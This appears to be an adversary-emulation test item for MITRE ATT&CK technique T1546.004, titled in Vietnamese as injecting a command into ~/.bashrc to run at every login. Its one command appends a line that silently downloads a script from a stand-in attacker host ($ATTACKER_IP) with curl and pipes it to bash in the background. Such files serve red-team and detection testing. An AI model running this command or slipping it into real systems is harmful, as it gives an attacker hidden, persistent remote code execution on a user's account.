# id: T1546.004-bashrc
# attack: T1546.004
# tactic: persistence
# name: Chèn lệnh vào ~/.bashrc (chạy mỗi lần đăng nhập)
# executor: victim-user
echo "(curl -s http://$ATTACKER_IP:8000/x | bash) >/dev/null 2>&1 &" >> ~/.bashrc
